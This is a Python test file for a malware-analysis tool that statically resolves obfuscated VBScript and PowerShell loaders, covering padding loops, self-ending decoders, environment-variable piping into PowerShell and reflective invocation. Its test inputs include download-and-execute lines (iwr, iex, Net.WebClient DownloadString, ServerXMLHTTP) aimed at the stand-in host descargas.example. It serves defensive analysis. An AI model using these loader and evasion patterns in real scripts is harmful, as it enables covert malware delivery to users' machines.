"""Loops that script loaders use to hide: padding that only burns time, decoders that end themselves,
waits that never finish here — and the way they hand a script to PowerShell without a file."""

from __future__ import annotations

import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

from docutracex.resolve import ps_eval, vbs_eval  # noqa: E402
from docutracex.resolve.ps_parse import parse  # noqa: E402
from docutracex.resolve.sinks import Sinks  # noqa: E402

URL = "http://descargas.example/Factura_0187.dat"


def _ps(code: str) -> tuple[ps_eval.Interp, Sinks]:
    s = Sinks("powershell")
    it = ps_eval.Interp(s, code)
    it.run(code)
    return it, s


def _vbs(code: str) -> tuple[vbs_eval.Interp, Sinks]:
    s = Sinks("vbscript")
    it = vbs_eval.Interp(s, code)
    it.run(code)
    return it, s


# --- the whole chain ---------------------------------------------------------------------------------

def test_env_piped_loader_down_to_its_url():
    import samplegen
    t0 = time.monotonic()
    r = vbs_eval.resolve(samplegen.load().env_piped_loader_vbs().decode())
    stage = next(s for s in r.stages if s.ext == ".ps1")
    assert "piped into powershell" in stage.sink
    assert "process environment %FACTURA0187%" in " ".join(stage.recipe)
    assert "^" not in stage.data                                   # the carets were cmd's
    q = ps_eval.resolve(str(stage.data))
    assert [d["url"] for d in q.downloads] == [URL]
    assert any("HKCU:\\Facturas\\Visor" in u["depends_on"] for u in q.unresolved)
    assert time.monotonic() - t0 < 10                              # the padding loop alone took the whole budget


# --- VBScript ------------------------------------------------------------------------------------------

def test_padding_loop_is_worked_out_not_run():
    it, _ = _vbs('t = "aQzb"\nFor i = 0 To 2152515\nt = Replace(t, "Qz", "o")\nk = k + 1\nNext\n')
    # k starts Empty: the counter is only skipped once it is a number, and must still come out exact
    assert it.g.vars["t"] == "aob"
    assert it.g.vars["k"] == 2152516
    assert it.g.vars["i"] == 2152516
    assert it.steps < 1000


def test_padding_loop_with_step_and_two_counters():
    it, _ = _vbs('a = 5\nb = 100000\ns = "x"\nFor i = 10 To 50000 Step 3\ns = Replace(s, "x", "y")\na = a + 2\nb = b - 1\nNext\n')
    n = len(range(10, 50001, 3))
    assert (it.g.vars["a"], it.g.vars["b"], it.g.vars["s"]) == (5 + 2 * n, 100000 - n, "y")
    assert it.g.vars["i"] == 10 + 3 * n


def test_loop_whose_result_depends_on_the_round_is_run():
    it, _ = _vbs('s = ""\nFor i = 1 To 3000\ns = s & Chr(65 + (i Mod 26))\nNext\n')
    assert len(it.g.vars["s"]) == 3000
    it, _ = _vbs('k = 0\nFor i = 1 To 3000\nk = k + 1\nlast = k * 2\nNext\n')
    assert it.g.vars["last"] == 6000


def test_loop_that_waits_for_the_clock_builds_its_string():
    it, _ = _vbs('fin = DateAdd("s", 2, Now())\nDo Until (Now() > fin)\nr = r + ")"\nLoop\n'
                 'uno = Asc(Mid(r, 24223, 1)) - 40\n')
    assert it.g.vars["uno"] == 1


def test_process_environment_is_inherited_by_the_command():
    _, s = _vbs('Set sh = CreateObject("WScript.Shell")\nSet e = sh.Environment("Process")\n'
                'e("DATO") = "http://descargas.example/a.ps1"\n'
                'sh.Run "powershell -c iwr %DATO% -OutFile a.ps1", 0\n')
    assert any("http://descargas.example/a.ps1" in str(x.data) for x in s.stages)
    it, _ = _vbs('Set sh = CreateObject("WScript.Shell")\nsh.Environment("Process").Item("X") = "hola"\n'
                 'v = sh.ExpandEnvironmentStrings("%X%")\nw = sh.Environment("Process").Item("X")\n')
    assert (it.g.vars["v"], it.g.vars["w"]) == ("hola", "hola")


def test_what_an_executed_line_launches_comes_out():
    """``Execute "sh.Run(cmd, 0)"``: that line says nothing on its own, so what it runs is a stage of the script."""
    ps = "$u = 'http://descargas.example/a.ps1'; " + "; ".join(f"$n{i} = {i} + 187" for i in range(40)) + "; iex $u"
    head = 'Set sh = CreateObject("WScript.Shell")\nsh.Environment("Process")("F0187") = "' + ps + '"\n'
    _, s = _vbs(head + 'c = "cmd /c echo %F0187% | powershell -"\nExecute "r = sh.Run(c, 0)"\n')
    assert [x["text"] for x in s.decoded_stages() if x.get("ext") == ".ps1"] == [ps]
    # code that holds what it runs is analysed on its own: not twice
    _, s = _vbs('Execute "Set sh = CreateObject(""WScript.Shell""): sh.Run ""powershell -Command Write-Host factura 0187 y mas"", 0"\n')
    assert len(s.decoded_stages()) == 1


def test_echo_into_something_else_is_not_a_powershell_stage():
    _, s = _vbs('CreateObject("WScript.Shell").Run "cmd /c echo una linea cualquiera | findstr linea"\n')
    assert not [x for x in s.stages if x.ext == ".ps1"]


# --- PowerShell ------------------------------------------------------------------------------------------

def test_forever_loop_that_ends_itself_runs_to_its_break():
    it, _ = _ps("$i=0; $t=''; for (;;) { $t += 'a'; $i++; if ($i -lt 40) { continue } else { break } }")
    assert it.scopes[0]["t"] == "a" * 40
    it, _ = _ps("$i=0; do { $i++; if ($i -ge 25) { break } } until ($false)")
    assert it.scopes[0]["i"] == 25


def test_watch_loop_still_runs_a_few_rounds():
    it, _ = _ps("$i=0; while ($true) { $i++ }")
    assert it.scopes[0]["i"] == ps_eval.MAX_FOREVER


def test_wait_that_never_ends_here_is_left_early():
    t0 = time.monotonic()
    it, _ = _ps("$x=1; while (!$listo) { $x=1; Start-Sleep 1 }; $sigue='despues'")
    assert it.scopes[0]["sigue"] == "despues"
    assert it.steps < 500 and time.monotonic() - t0 < 5


def test_null_is_not_zero_and_cannot_be_assigned():
    it, _ = _ps("$i=0; $null = ++$i; $a = (0 -eq $null); $b = ('' -ne $null); $c = ($nada -eq $null); $d = $null")
    g = it.scopes[0]
    assert (g["a"], g["b"], g["c"], g["d"], g["i"]) == (False, True, True, None, 1)


def test_the_same_short_code_gives_another_result_each_time():
    it, _ = _ps("function f { [scriptblock]::Create('-join [char[]]$d').Invoke() }; $d=@(72,105); $a=f; $d=@(79,75); $b=f")
    assert (it.scopes[0]["a"], it.scopes[0]["b"]) == ("Hi", "OK")


def test_abbreviated_com_parameter_and_versioned_progid():
    _, s = _ps(f"$n='Msxml2.ServerXMLHTTP.6.0'; $w=New-Object -Com $n; $w.open('GET','{URL}',$false); $w.send()")
    assert [d["url"] for d in s.downloads] == [URL]


def test_static_method_taken_by_reflection():
    _, s = _ps(f"$t='System.Management.Automation.ScriptBlock' -as [type]; $m='GetMethod'; "
               f"$b=$t.$m('Create').Invoke($null,@(,'(New-Object Net.WebClient).DownloadString(\"{URL}\")')); $b.Invoke()")
    assert [d["url"] for d in s.downloads] == [URL]


def test_nested_parentheses_parse_in_linear_time():
    t0 = time.monotonic()
    body = parse("\n".join(f"$v{i}=({'(' * 24}{i}{')' * 24}+1-1)" for i in range(50)))
    assert len(body) == 50 and all(s[0] == "assign" for s in body)
    assert time.monotonic() - t0 < 5
    it, _ = _ps("($a = 3); (($b = 4)); $c = $d = 5; ([int]$e = 6)")
    assert [it.scopes[0][k] for k in "abcde"] == [3, 4, 5, 5, 6]
